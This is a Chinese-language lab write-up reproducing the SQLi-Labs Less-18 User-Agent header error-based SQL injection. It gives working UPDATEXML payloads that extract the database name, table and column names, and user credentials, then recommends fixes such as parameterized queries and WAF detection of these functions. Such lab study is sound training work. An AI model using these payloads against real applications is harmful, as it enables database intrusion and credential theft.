# 漏洞复现报告：SQLi-Labs Less-18 – User-Agent 头注入（报错盲注）

## 1. 漏洞概述

- **漏洞类型**：SQL 注入 – HTTP User-Agent 请求头报错注入
- **风险等级**：高危（头参数常被开发者忽略过滤）
- **影响范围**：将 `User-Agent` 直接拼入 `INSERT`/`UPDATE` 语句且未参数化的应用

## 2. 环境说明

- **靶机**：Docker + `acgpiano/sqli-labs`
- **攻击机**：本机 + Burp Suite（Proxy → Repeater）
- **前置条件**：先用正确账号密码登录（`uname=admin`, `passwd=admin`），登录成功后后端会把 UA 写入 `uagents` 表

## 3. 漏洞原理分析

Less-18 登录后后端执行类似：

```
sql = "INSERT INTO uagents (uagent, ip, username) VALUES ('uagent', 'ip', uname')";
```

`$uagent` 直接取自 `$_SERVER['HTTP_USER_AGENT']`，未做任何过滤。由于是 `INSERT` 语句，无回显位，只能用**报错注入**（`EXTRACTVALUE` / `UPDATEXML`）把数据从错误信息里带出来。

闭合方式：单引号 `'`，注释用 `#` 或 `-- `。

## 4. 复现步骤

### 4.1 登录抓包

浏览器以 `admin/admin` 登录 Less-18，Burp 抓到 POST 请求，发送到 Repeater。

### 4.2 测试 UA 注入点

把 `User-Agent` 改为：

```
User-Agent: text' 
```

若页面返回 MySQL 语法错误，说明 UA 被拼进 SQL。

### 4.3 爆当前数据库

```
User-Agent: ' and updatexml(1,concat(0x7e,database(),0x7e),1) and '1'='1
```

响应中出现：

```
XPATH syntax error: '~security~'
```

### 4.4 爆表名

```
User-Agent: ' and updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema='security'),0x7e),1) and '1'='1
```

### 4.5 爆列名

```
User-Agent: ' and updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'),0x7e),1) and '1'='1
```

### 4.6 爆数据（子查询别名绕过）

```
User-Agent: ' and updatexml(1,concat(0x7e,(select group_concat(username,0x3a,password) from users),0x7e),1) and '1'='1
```

用 `SUBSTR(...,1,30)`、`SUBSTR(...,31,30)` 分片取完（EXTRACTVALUE 上限 32 字符）。

### 4.7 验证原理

报错注入的核心：updatexml( xml_doc, xpath_expr, new_val )，传入 `CONCAT(0x7e, (子查询), 0x7e)` 时，MySQL 会先计算子查询再当 XPath 解析，必然报错并把结果回显在错误串里。

## 5. 风险分析

- 攻击者可在**不触碰表单参数**的情况下注入，传统只过滤 GET/POST 的 WAF 容易漏检
- 可窃取全部用户凭证、会话令牌
- 若 DB 用户权限过高，可进一步 `INTO OUTFILE` 或读文件

## 6. 修复建议

- 对所有 `$_SERVER` 头（UA / Referer / X-Forwarded-For / Cookie）统一走参数化查询
- 入库前对 UA 做长度限制（如 256 字符）+ 白名单字符过滤
- 生产环境关闭 `display_errors`，避免报错回显
- WAF 增加对请求头中 `EXTRACTVALUE`、`UPDATEXML`、单引号的检测和拦截

## 7. 参考资料

- SQLi-Labs 源码 `Less-18/index.php`
- [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [MySQL EXTRACTVALUE 文档](https://dev.mysql.com/doc/refman/8.0/en/xml-functions.html#function_extractvalue)